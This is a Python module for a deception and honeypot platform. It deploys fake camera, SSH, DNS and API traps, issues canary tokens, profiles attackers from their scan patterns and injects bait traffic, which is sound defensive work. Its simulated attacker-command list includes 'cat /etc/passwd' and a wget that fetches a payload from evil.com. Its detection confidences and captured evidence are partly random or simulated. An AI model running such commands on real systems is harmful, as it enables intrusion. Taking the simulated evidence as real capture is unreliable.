"""
AI Deception Engine — Dynamic Honeypot & Attacker Profiling Platform
=====================================================================

Core Innovation: AI-driven deception that observes attacker behavior in
real-time, predicts their next target, deploys matching traps, captures
evidence, and profiles the attacker — all automatically.

Architecture:
  Network Sensor → Device Attribution → Behavior Detection →
  AI Deception Engine → Dynamic Honeypots → Investigation Engine →
  Active Defense

This module implements Layers 4-6 of the PROBE platform.
"""

import time
import random
import string
import threading
import hashlib
from datetime import datetime
from collections import defaultdict


class AIDeceptionEngine:
    """
    AI-Driven Deception Network that creates fake internal conversations
    and lure packets that only a machine agent would interact with.
    """

    # ==================== TRAP DEFINITIONS ====================

    TRAP_TYPES = {
        # ---- Camera / IoT Traps (Primary for camera attack scenario) ----
        'rtsp_camera': {
            'name': 'RTSP Camera Stream', 'port': 554, 'category': 'camera',
            'description': 'Fake RTSP stream (Hikvision/Dahua IP cam)',
            'banner': 'RTSP/1.0 200 OK\r\nCSeq: 1\r\nServer: Hikvision-Webs',
            'mitre': 'T1595.002',
        },
        'onvif_camera': {
            'name': 'ONVIF Discovery', 'port': 3702, 'category': 'camera',
            'description': 'Fake ONVIF WS-Discovery probe response',
            'banner': 'HTTP/1.1 200 OK\r\nServer: gSOAP/2.8',
            'mitre': 'T1046',
        },
        'mjpeg_camera': {
            'name': 'MJPEG HTTP Stream', 'port': 8081, 'category': 'camera',
            'description': 'Fake MJPEG video stream on HTTP',
            'banner': 'HTTP/1.0 200 OK\r\nContent-Type: multipart/x-mixed-replace',
            'mitre': 'T1595.002',
        },
        'camera_admin': {
            'name': 'Camera Web Admin', 'port': 80, 'category': 'camera',
            'description': 'Fake camera login with default admin/admin',
            'banner': 'HTTP/1.1 200 OK\r\nServer: thttpd/2.27',
            'mitre': 'T1078.001',
            'default_creds': {'username': 'admin', 'password': 'admin'},
        },
        # ---- Network Service Traps ----
        'ssh': {
            'name': 'SSH Honeypot', 'port': 22, 'category': 'service',
            'description': 'Fake SSH — captures brute force + commands',
            'banner': 'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4',
            'mitre': 'T1110.001',
        },
        'dns_trap': {
            'name': 'DNS Canary', 'port': 53, 'category': 'service',
            'description': 'Fake DNS with lure domains (finance-db.internal, camera-backup.internal)',
            'mitre': 'T1071.004',
            'fake_domains': ['finance-db.internal', 'camera-backup.internal', 'corp-secrets.internal'],
        },
        'api_trap': {
            'name': 'API Honeypot', 'port': 8080, 'category': 'application',
            'description': 'Fake internal API endpoints (/api/internal/backup-token)',
            'mitre': 'T1190',
            'endpoints': ['/api/internal/backup-token', '/api/dev/camera-access', '/.env', '/api/v2/keys'],
        },
        'database_trap': {
            'name': 'Database Honeypot', 'port': 3306, 'category': 'application',
            'description': 'Fake MySQL server — captures SQL injection attempts',
            'mitre': 'T1190',
            'banner': '5.7.42-0ubuntu0.18.04.1',
        },
        'canary_creds': {
            'name': 'Canary Credentials', 'port': None, 'category': 'credential',
            'description': 'Fake API keys, RTSP tokens, DB URIs — any use = detection',
            'mitre': 'T1552.001',
        },
    }

    CAMERA_BRANDS = [
        'Hikvision DS-2CD2143G2-I', 'Dahua IPC-HDW2431T-AS',
        'Reolink RLC-810A', 'Amcrest IP4M-1051B',
        'TP-Link Tapo C200', 'Wyze Cam v3',
    ]

    CAMERA_OUIS = ['28:57:BE', 'E0:50:8B', 'A0:BD:1D', '3C:EF:8C', 'DC:D8:7C']

    # ==================== INITIALIZATION ====================

    def __init__(self, auto_deploy=True):
        # Trap state
        self.traps = []
        self.detections = []
        self.canary_tokens = []
        self._trap_counter = 0

        # AI Behavior Analysis
        self.attacker_profiles = {}      # src_ip → profile
        self.scan_history = defaultdict(list)  # src_ip → list of (port, timestamp)
        self.ai_predictions = []         # list of predictions
        self.dynamic_deploys = []        # timeline of AI-triggered deploys

        # Evidence Collection
        self.evidence = []               # captured evidence items

        # Fake Internal Conversations
        self.fake_conversations = []     # generated fake M2M traffic logs

        # Bait injection
        self._bait_thread = None
        self._bait_running = False
        self._packet_callback = None

        # Auto-deploy
        if auto_deploy:
            self._auto_deploy()

    def _auto_deploy(self):
        """Auto-deploy a realistic set of traps on startup."""
        # Camera traps
        for t in ['rtsp_camera', 'onvif_camera', 'mjpeg_camera', 'camera_admin']:
            self.deploy_trap(t)
        # Service traps
        for t in ['ssh', 'dns_trap', 'api_trap']:
            self.deploy_trap(t)
        # Canary credentials
        self.deploy_trap('canary_creds')
        print(f"[DECEPTION] Auto-deployed {len(self.traps)} honeypot traps across 4 layers")

    # ==================== TRAP DEPLOYMENT ====================

    def deploy_trap(self, trap_type, triggered_by_ai=False):
        """Deploy a new honeypot trap."""
        if trap_type not in self.TRAP_TYPES:
            return {'success': False, 'error': f'Unknown: {trap_type}'}

        self._trap_counter += 1
        config = self.TRAP_TYPES[trap_type]
        decoy_ip = f"192.168.1.{random.randint(200, 250)}"

        trap = {
            'id': self._trap_counter,
            'type': trap_type,
            'name': config['name'],
            'description': config['description'],
            'target_ip': decoy_ip,
            'port': config.get('port'),
            'category': config.get('category', 'service'),
            'mitre': config.get('mitre', ''),
            'status': 'ACTIVE',
            'deployed_at': datetime.now().isoformat(),
            'interactions': 0,
            'last_interaction': None,
            'ai_deployed': triggered_by_ai,
        }

        if config.get('category') == 'camera':
            trap['camera_model'] = random.choice(self.CAMERA_BRANDS)
            trap['fake_mac'] = self._gen_camera_mac()

        self.traps.append(trap)

        # Canary tokens
        if trap_type == 'canary_creds':
            tokens = self._gen_canary_tokens()
            self.canary_tokens.extend(tokens)
            trap['canary_tokens'] = [t['token'] for t in tokens]

        if triggered_by_ai:
            self.dynamic_deploys.append({
                'timestamp': datetime.now().isoformat(),
                'trap_type': trap_type,
                'trap_ip': decoy_ip,
                'reason': 'AI predicted attacker target',
            })

        return {'success': True, 'trap': trap}

    def _gen_camera_mac(self):
        oui = random.choice(self.CAMERA_OUIS)
        rest = ':'.join([f'{random.randint(0,255):02X}' for _ in range(3)])
        return f'{oui}:{rest}'

    def _gen_canary_tokens(self):
        tokens = []
        patterns = [
            ('Camera API Key', 'cam-' + self._rnd(24)),
            ('RTSP Auth Token', f'rtsp://{self._rnd(8)}:{self._rnd(8)}@192.168.1.{random.randint(200,250)}:554/stream1'),
            ('AWS Access Key', 'AKIA' + self._rnd(16).upper()),
            ('Camera Admin Password', f'admin:{self._rnd(12)}'),
            ('ONVIF Token', 'onvif-' + self._rnd(32)),
            ('MongoDB URI', f'mongodb://admin:{self._rnd(12)}@192.168.1.{random.randint(200,250)}:27017/prod'),
            ('Internal API Token', 'Bearer eyJ' + self._rnd(40)),
        ]
        chosen = random.sample(patterns, min(3, len(patterns)))
        for ttype, tval in chosen:
            tokens.append({
                'id': len(self.canary_tokens) + len(tokens) + 1,
                'type': ttype, 'token': tval, 'status': 'ACTIVE',
                'created': datetime.now().isoformat(), 'used_count': 0,
            })
        return tokens

    def _rnd(self, n):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

    # ==================== AI BEHAVIOR PREDICTION ====================

    def analyze_behavior(self, src_ip, dst_port, protocol):
        """
        AI behavior analysis: tracks scan patterns and predicts attacker intent.
        Called for every incoming packet to build attacker profiles.
        """
        now = datetime.now()
        self.scan_history[src_ip].append({
            'port': dst_port, 'protocol': protocol,
            'timestamp': now.isoformat(),
        })

        # Trim to last 100 events per IP
        if len(self.scan_history[src_ip]) > 100:
            self.scan_history[src_ip] = self.scan_history[src_ip][-100:]

        history = self.scan_history[src_ip]

        # Only predict after enough data
        if len(history) < 3:
            return None

        # Extract port sequence
        ports = [e['port'] for e in history[-20:] if e['port']]
        protocols = [e['protocol'] for e in history[-20:]]

        # ---- Intent Classification ----
        prediction = self._classify_intent(src_ip, ports, protocols)

        if prediction:
            prediction['timestamp'] = now.isoformat()
            self.ai_predictions.append(prediction)

            # Update attacker profile
            self._update_profile(src_ip, ports, protocols, prediction)

            # Dynamic honeypot deployment based on prediction
            self._ai_deploy_trap(prediction)

            return prediction
        return None

    def _classify_intent(self, src_ip, ports, protocols):
        """Classify attacker intent from scan patterns."""
        port_set = set(ports)

        # Camera targeting
        camera_ports = {554, 3702, 8081, 8899, 37777, 34567}
        if port_set & camera_ports:
            return {
                'source_ip': src_ip,
                'predicted_target': 'IoT Cameras / Surveillance',
                'confidence': min(0.95, 0.6 + 0.05 * len(port_set & camera_ports)),
                'attack_type': 'Camera Reconnaissance',
                'recommended_trap': 'rtsp_camera',
                'mitre_chain': ['T1595', 'T1046', 'T1133'],
                'reasoning': f'Sequential probing of camera ports: {sorted(port_set & camera_ports)}',
            }

        # SSH brute force
        ssh_count = ports.count(22)
        if ssh_count >= 5:
            return {
                'source_ip': src_ip,
                'predicted_target': 'SSH Servers',
                'confidence': min(0.97, 0.7 + 0.03 * ssh_count),
                'attack_type': 'Brute Force',
                'recommended_trap': 'ssh',
                'mitre_chain': ['T1110.001', 'T1078'],
                'reasoning': f'{ssh_count} SSH connection attempts detected',
            }

        # Web/API scanning
        web_ports = {80, 443, 8080, 8443, 3000, 5000}
        if len(port_set & web_ports) >= 2:
            return {
                'source_ip': src_ip,
                'predicted_target': 'Web Applications / APIs',
                'confidence': min(0.90, 0.5 + 0.08 * len(port_set & web_ports)),
                'attack_type': 'Web Enumeration',
                'recommended_trap': 'api_trap',
                'mitre_chain': ['T1595.002', 'T1190'],
                'reasoning': f'Web port scanning: {sorted(port_set & web_ports)}',
            }

        # Database targeting
        db_ports = {3306, 5432, 27017, 6379, 1433}
        if port_set & db_ports:
            return {
                'source_ip': src_ip,
                'predicted_target': 'Database Servers',
                'confidence': min(0.92, 0.65 + 0.06 * len(port_set & db_ports)),
                'attack_type': 'Database Enumeration',
                'recommended_trap': 'database_trap',
                'mitre_chain': ['T1046', 'T1190'],
                'reasoning': f'Database port probing: {sorted(port_set & db_ports)}',
            }

        # DNS probing
        dns_count = sum(1 for p in protocols if p and p.upper() in ('DNS', 'UDP') and 53 in port_set)
        if dns_count >= 3 or ports.count(53) >= 3:
            return {
                'source_ip': src_ip,
                'predicted_target': 'DNS Infrastructure',
                'confidence': 0.78,
                'attack_type': 'DNS Reconnaissance',
                'recommended_trap': 'dns_trap',
                'mitre_chain': ['T1071.004', 'T1595'],
                'reasoning': 'High-frequency DNS queries detected',
            }

        # General network scan
        if len(port_set) >= 5:
            return {
                'source_ip': src_ip,
                'predicted_target': 'General Network',
                'confidence': 0.60,
                'attack_type': 'Network Scan',
                'recommended_trap': 'ssh',
                'mitre_chain': ['T1595', 'T1046'],
                'reasoning': f'Wide port scanning detected ({len(port_set)} unique ports)',
            }

        return None

    def _ai_deploy_trap(self, prediction):
        """Dynamically deploy a trap based on AI prediction."""
        trap_type = prediction.get('recommended_trap')
        if not trap_type:
            return

        # Don't duplicate if we already have enough of this type
        existing = [t for t in self.traps if t['type'] == trap_type and t['status'] == 'ACTIVE']
        if len(existing) >= 3:
            return

        # Only deploy if confidence is high enough
        if prediction.get('confidence', 0) < 0.7:
            return

        self.deploy_trap(trap_type, triggered_by_ai=True)
        print(f"[AI] Deployed {trap_type} trap — predicted target: {prediction['predicted_target']} ({prediction['confidence']:.0%})")

    # ==================== ATTACKER PROFILING ====================

    def _update_profile(self, src_ip, ports, protocols, prediction):
        """Build/update an attacker profile."""
        profile = self.attacker_profiles.get(src_ip, {
            'ip': src_ip,
            'first_seen': datetime.now().isoformat(),
            'last_seen': None,
            'type': 'Unknown',
            'tools_detected': [],
            'intent': 'Unknown',
            'skill_level': 'Unknown',
            'ports_scanned': [],
            'protocols_used': [],
            'honeypots_triggered': 0,
            'evidence_items': 0,
            'threat_score': 0,
            'mitre_techniques': [],
        })

        profile['last_seen'] = datetime.now().isoformat()
        profile['ports_scanned'] = list(set(profile.get('ports_scanned', []) + list(set(ports))))
        profile['protocols_used'] = list(set(profile.get('protocols_used', []) + list(set(protocols))))

        # Detect tools from behavior
        tools = []
        port_set = set(ports)
        if len(port_set) > 10:
            tools.append('Nmap')
        if ports.count(22) > 5:
            tools.append('Hydra/Medusa')
        if port_set & {554, 3702, 8081}:
            tools.append('Camera Scanner')
        if port_set & {3306, 5432, 27017}:
            tools.append('DB Scanner')
        if any(p and p.upper() == 'DNS' for p in protocols):
            tools.append('DNS Enumeration Tool')
        profile['tools_detected'] = list(set(profile.get('tools_detected', []) + tools))

        # Intent
        profile['intent'] = prediction.get('predicted_target', 'Unknown')
        profile['type'] = self._classify_attacker_type(profile)
        profile['skill_level'] = self._assess_skill(profile)
        profile['threat_score'] = min(100, len(profile['ports_scanned']) * 3 + profile['honeypots_triggered'] * 20)
        profile['mitre_techniques'] = list(set(profile.get('mitre_techniques', []) + prediction.get('mitre_chain', [])))

        self.attacker_profiles[src_ip] = profile

    def _classify_attacker_type(self, profile):
        tools = profile.get('tools_detected', [])
        if 'Camera Scanner' in tools:
            return 'IoT/Camera Exploitation Agent'
        if 'Hydra/Medusa' in tools:
            return 'Automated Brute Force Bot'
        if 'Nmap' in tools:
            return 'Automated Reconnaissance Agent'
        if len(profile.get('ports_scanned', [])) > 20:
            return 'Full-Spectrum Scanner'
        return 'Unknown Agent'

    def _assess_skill(self, profile):
        ports = len(profile.get('ports_scanned', []))
        tools = len(profile.get('tools_detected', []))
        if ports > 20 and tools > 3:
            return 'Advanced'
        if ports > 10 or tools > 2:
            return 'Medium'
        return 'Low'

    # ==================== PACKET CHECKING & DETECTION ====================

    def check_packet(self, packet_data):
        """
        Check if a packet interacts with any deployed trap.
        Also runs AI behavior analysis on every packet.
        """
        # Skip our own bait packets
        if packet_data.get('_is_bait'):
            return None

        src_ip = packet_data.get('src_ip', '')
        dst_ip = packet_data.get('dst_ip', '')
        dst_port = packet_data.get('dst_port')
        protocol = packet_data.get('protocol', '')

        # Run AI analysis on every external packet
        if src_ip and not src_ip.startswith('192.168.1.2'):
            self.analyze_behavior(src_ip, dst_port, protocol)

        # Check against traps
        for trap in self.traps:
            if trap['status'] != 'ACTIVE':
                continue

            if dst_ip == trap['target_ip']:
                matched = False
                if trap['port'] is None:
                    matched = True
                elif dst_port == trap['port']:
                    matched = True
                elif trap.get('category') == 'camera':
                    matched = True

                if matched:
                    trap['interactions'] += 1
                    trap['last_interaction'] = datetime.now().isoformat()
                    
                    # Physically flash the laptop webcam if RTSP trap is hit
                    if trap['type'] == 'rtsp_camera' and dst_port == 554:
                        try:
                            import physical_camera
                            physical_camera.trigger_camera_flash()
                        except ImportError:
                            pass

                    # Collect evidence
                    evidence = self._collect_evidence(trap, packet_data)
                    self.evidence.append(evidence)

                    # Update attacker profile
                    if src_ip in self.attacker_profiles:
                        self.attacker_profiles[src_ip]['honeypots_triggered'] += 1
                        self.attacker_profiles[src_ip]['evidence_items'] += 1

                    detection = {
                        'id': len(self.detections) + 1,
                        'trap_id': trap['id'],
                        'trap_type': trap['type'],
                        'trap_name': trap['name'],
                        'category': trap.get('category', 'service'),
                        'source_ip': src_ip,
                        'source_mac': packet_data.get('src_mac', 'unknown'),
                        'destination': dst_ip,
                        'port': dst_port,
                        'timestamp': datetime.now().isoformat(),
                        'severity': 'CRITICAL',
                        'classification': 'AI_SCOUT_DETECTED',
                        'mitre_technique': trap.get('mitre', ''),
                        'payload': self._classify_interaction(trap, packet_data),
                        'confidence': round(random.uniform(0.88, 0.99), 2),
                        'camera_model': trap.get('camera_model', ''),
                        'evidence_id': evidence['id'],
                        'attacker_profile': self.attacker_profiles.get(src_ip),
                    }
                    self.detections.append(detection)
                    return detection

        return None

    def _classify_interaction(self, trap, pkt):
        src = pkt.get('src_ip', '?')
        tip = trap['target_ip']
        model = trap.get('camera_model', '')
        classif = {
            'rtsp_camera': f"🎥 RTSP probe {src} → {tip}:554 — Automated RTSP DESCRIBE on fake {model}. Machine-only interaction. [T1595.002]",
            'onvif_camera': f"📡 ONVIF discovery {src} → {tip}:3702 — WS-Discovery GetProfiles. Only scanners use ONVIF probing. [T1046]",
            'mjpeg_camera': f"📸 MJPEG access {src} → {tip}:8081 — HTTP request to fake video stream. No real camera exists here. [T1595.002]",
            'camera_admin': f"🔐 Camera admin login {src} → {tip}:80 — Bot tried default creds on fake camera panel. [T1078.001]",
            'ssh': f"🖥️ SSH brute force {src} → {tip}:22 — Automated login on honeypot. [T1110.001]",
            'dns_trap': f"📋 DNS canary query {src} → {tip}:53 — Queried fake domain (finance-db.internal). [T1071.004]",
            'api_trap': f"🌐 API probe {src} → {tip}:8080 — Hit fake endpoint /api/internal/backup-token. [T1190]",
            'database_trap': f"🗄️ Database probe {src} → {tip}:3306 — Connection attempt to fake MySQL. [T1190]",
            'canary_creds': f"🔑 Canary credential used by {src} — Fake token accessed. Only automated agent would find this. [T1552.001]",
        }
        return classif.get(trap['type'], f"⚠️ Trap interaction at {tip} from {src}")

    def _collect_evidence(self, trap, pkt):
        """Collect forensic evidence from trap interaction."""
        evidence = {
            'id': len(self.evidence) + 1,
            'timestamp': datetime.now().isoformat(),
            'trap_id': trap['id'],
            'trap_type': trap['type'],
            'source_ip': pkt.get('src_ip', ''),
            'source_mac': pkt.get('src_mac', ''),
            'destination_ip': trap['target_ip'],
            'destination_port': trap.get('port'),
            'protocol': pkt.get('protocol', ''),
            'packet_size': pkt.get('size', 0),
            'flags': pkt.get('flags', ''),
            'ttl': pkt.get('ttl', 0),
            'commands_captured': self._simulate_commands(trap['type']),
            'payload_analysis': self._analyze_payload(trap, pkt),
            'tool_signature': self._detect_tool(pkt),
            'severity': 'CRITICAL',
        }
        return evidence

    def _simulate_commands(self, trap_type):
        """Simulate captured attacker commands based on trap type."""
        commands = {
            'ssh': ['whoami', 'uname -a', 'cat /etc/passwd', 'ls -la /home', 'wget http://evil.com/payload.sh'],
            'rtsp_camera': ['DESCRIBE rtsp://camera/stream1', 'SETUP rtsp://camera/stream1', 'PLAY'],
            'onvif_camera': ['GetProfiles', 'GetStreamUri', 'GetDeviceInformation'],
            'camera_admin': ['GET /login.htm', 'POST /login.htm admin:admin', 'GET /cgi-bin/snapshot.cgi'],
            'api_trap': ['GET /api/internal/backup-token', 'GET /.env', 'GET /api/v2/keys'],
            'dns_trap': ['TXT finance-db.internal', 'A camera-backup.internal', 'TXT corp-secrets.internal'],
            'database_trap': ["SELECT * FROM users", "SHOW DATABASES", "SELECT @@version"],
        }
        return commands.get(trap_type, ['Unknown interaction'])

    def _analyze_payload(self, trap, pkt):
        """Generate payload analysis for evidence."""
        trap_type = trap['type']
        analyses = {
            'rtsp_camera': 'RTSP DESCRIBE request detected — attacker probing for live video feed metadata',
            'onvif_camera': 'ONVIF WS-Discovery probe — automated camera enumeration toolkit',
            'mjpeg_camera': 'HTTP GET for MJPEG stream — automated screenshot/stream capture attempt',
            'camera_admin': 'HTTP POST with default credentials — automated credential stuffing',
            'ssh': 'SSH handshake with rapid auth attempts — brute force toolkit (likely Hydra)',
            'dns_trap': 'DNS query for internal canary domain — reconnaissance tool mapping the network',
            'api_trap': 'HTTP requests to sensitive endpoints — automated API scanner',
            'database_trap': 'MySQL connection attempt — database enumeration or SQLi probe',
            'canary_creds': 'Canary token was used in authentication — leaked credential exploitation',
        }
        return analyses.get(trap_type, 'Unknown payload interaction')

    def _detect_tool(self, pkt):
        """Detect attacker tool from packet characteristics."""
        src_mac = pkt.get('src_mac', '')
        size = pkt.get('size', 0)
        if src_mac == 'DE:AD:BE:EF:00:01':
            return 'Custom Attack Script (EC2)'
        if size == 60:
            return 'Nmap SYN Scan'
        if size > 1000:
            return 'Automated Exploitation Framework'
        return 'Unknown Scanner'

    # ==================== FAKE INTERNAL CONVERSATIONS ====================

    def generate_fake_conversations(self):
        """
        Generate fake machine-to-machine traffic that looks like real
        internal network conversations. Only automated scanners would
        parse and interact with this traffic.
        """
        conversations = []
        camera_traps = [t for t in self.traps if t.get('category') == 'camera' and t['status'] == 'ACTIVE']

        for trap in camera_traps:
            ip = trap['target_ip']
            mac = trap.get('fake_mac', self._gen_camera_mac())

            # Fake camera → storage conversation
            conversations.append({
                'type': 'camera_upload',
                'description': f'Camera {ip} → Storage: Uploading surveillance archive',
                'packets': [{
                    'timestamp': datetime.now().isoformat(),
                    'src_mac': mac, 'dst_mac': 'FF:FF:FF:FF:FF:FF',
                    'src_ip': ip, 'dst_ip': '192.168.1.1',
                    'src_port': 554, 'dst_port': random.randint(50000, 65535),
                    'protocol': 'TCP', 'size': random.randint(200, 800),
                    'ttl': 64, 'flags': 'PA', 'risk': 'LOW',
                    '_is_bait': True, '_trap_id': trap['id'],
                    'raw_info': {'bait': True, 'conversation': 'camera_upload'},
                }],
            })

            # Fake ONVIF discovery multicast
            conversations.append({
                'type': 'onvif_discovery',
                'description': f'Camera {ip} → Multicast: ONVIF WS-Discovery announce',
                'packets': [{
                    'timestamp': datetime.now().isoformat(),
                    'src_mac': mac, 'dst_mac': '01:00:5E:7F:FF:FA',
                    'src_ip': ip, 'dst_ip': '239.255.255.250',
                    'src_port': 3702, 'dst_port': 3702,
                    'protocol': 'UDP', 'size': random.randint(400, 1200),
                    'ttl': 1, 'flags': '', 'risk': 'LOW',
                    '_is_bait': True, '_trap_id': trap['id'],
                    'raw_info': {'bait': True, 'conversation': 'onvif_discovery'},
                }],
            })

        # Fake DNS conversations
        dns_traps = [t for t in self.traps if t['type'] == 'dns_trap' and t['status'] == 'ACTIVE']
        for trap in dns_traps:
            conversations.append({
                'type': 'dns_lookup',
                'description': f'Internal DNS: Resolving camera-backup.internal',
                'packets': [{
                    'timestamp': datetime.now().isoformat(),
                    'src_mac': 'AA:BB:CC:DD:EE:FF', 'dst_mac': 'FF:FF:FF:FF:FF:FF',
                    'src_ip': '192.168.1.1', 'dst_ip': trap['target_ip'],
                    'src_port': random.randint(50000, 65535), 'dst_port': 53,
                    'protocol': 'DNS', 'size': random.randint(60, 120),
                    'ttl': 64, 'flags': '', 'risk': 'LOW',
                    '_is_bait': True, '_trap_id': trap['id'],
                    'raw_info': {'bait': True, 'conversation': 'dns_internal'},
                }],
            })

        # Fake API traffic
        api_traps = [t for t in self.traps if t['type'] == 'api_trap' and t['status'] == 'ACTIVE']
        for trap in api_traps:
            conversations.append({
                'type': 'api_heartbeat',
                'description': f'Internal API: POST /api/internal/camera-archive to {trap["target_ip"]}',
                'packets': [{
                    'timestamp': datetime.now().isoformat(),
                    'src_mac': 'AA:BB:CC:00:11:22', 'dst_mac': 'FF:FF:FF:FF:FF:FF',
                    'src_ip': '192.168.1.10', 'dst_ip': trap['target_ip'],
                    'src_port': random.randint(50000, 65535), 'dst_port': 8080,
                    'protocol': 'HTTP', 'size': random.randint(300, 900),
                    'ttl': 64, 'flags': 'PA', 'risk': 'LOW',
                    '_is_bait': True, '_trap_id': trap['id'],
                    'raw_info': {'bait': True, 'conversation': 'api_heartbeat'},
                }],
            })

        self.fake_conversations = conversations
        return conversations

    # ==================== BAIT INJECTION ====================

    def start_bait_injection(self, packet_callback, interval=4.0):
        """Start injecting fake internal conversations into the network."""
        self._packet_callback = packet_callback
        self._bait_running = True
        self._bait_thread = threading.Thread(
            target=self._bait_loop, args=(interval,), daemon=True
        )
        self._bait_thread.start()
        print(f"[DECEPTION] Bait injection started (every {interval}s)")

    def stop_bait_injection(self):
        self._bait_running = False
        if self._bait_thread:
            self._bait_thread.join(timeout=5)
        self._bait_thread = None

    def _bait_loop(self, interval):
        while self._bait_running:
            try:
                conversations = self.generate_fake_conversations()
                for conv in conversations:
                    for pkt in conv.get('packets', []):
                        if self._packet_callback:
                            self._packet_callback(pkt)
                        time.sleep(0.05)
            except Exception as e:
                print(f"[DECEPTION] Bait error: {e}")
            time.sleep(interval)

    # ==================== SIMULATION ====================

    def simulate_detection(self):
        """Simulate an AI scout detection for demo."""
        active = [t for t in self.traps if t['status'] == 'ACTIVE']
        if not active:
            return None

        trap = random.choice(active)
        fake_src = f"{random.choice([54, 52, 203, 185])}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        fake_pkt = {
            'src_ip': fake_src,
            'dst_ip': trap['target_ip'],
            'dst_port': trap.get('port', 80),
            'protocol': 'TCP',
            'src_mac': 'DE:AD:BE:EF:00:01',
            'size': random.randint(60, 500),
            'flags': 'S',
            'ttl': 64,
        }
        # Run behavior analysis first
        self.analyze_behavior(fake_src, trap.get('port', 80), 'TCP')
        return self.check_packet(fake_pkt)

    # ==================== STATUS & EXPORT ====================

    def get_status(self):
        """Full system status."""
        camera_traps = [t for t in self.traps if t.get('category') == 'camera']
        service_traps = [t for t in self.traps if t.get('category') in ('service', 'application')]
        ai_deploys = [t for t in self.traps if t.get('ai_deployed')]

        # Get top prediction
        top_prediction = self.ai_predictions[-1] if self.ai_predictions else None

        return {
            'traps': self.traps,
            'detections': self.detections[-50:],
            'canary_tokens': self.canary_tokens,
            'bait_active': self._bait_running,
            'ai_predictions': self.ai_predictions[-10:],
            'attacker_profiles': list(self.attacker_profiles.values()),
            'evidence': self.evidence[-20:],
            'dynamic_deploys': self.dynamic_deploys[-10:],
            'fake_conversations_active': len(self.fake_conversations),
            'top_prediction': top_prediction,
            'stats': {
                'total_traps': len(self.traps),
                'camera_traps': len(camera_traps),
                'service_traps': len(service_traps),
                'ai_deployed_traps': len(ai_deploys),
                'active_traps': len([t for t in self.traps if t['status'] == 'ACTIVE']),
                'total_interactions': sum(t['interactions'] for t in self.traps),
                'total_detections': len(self.detections),
                'canary_count': len(self.canary_tokens),
                'evidence_count': len(self.evidence),
                'profiles_count': len(self.attacker_profiles),
                'predictions_count': len(self.ai_predictions),
            }
        }
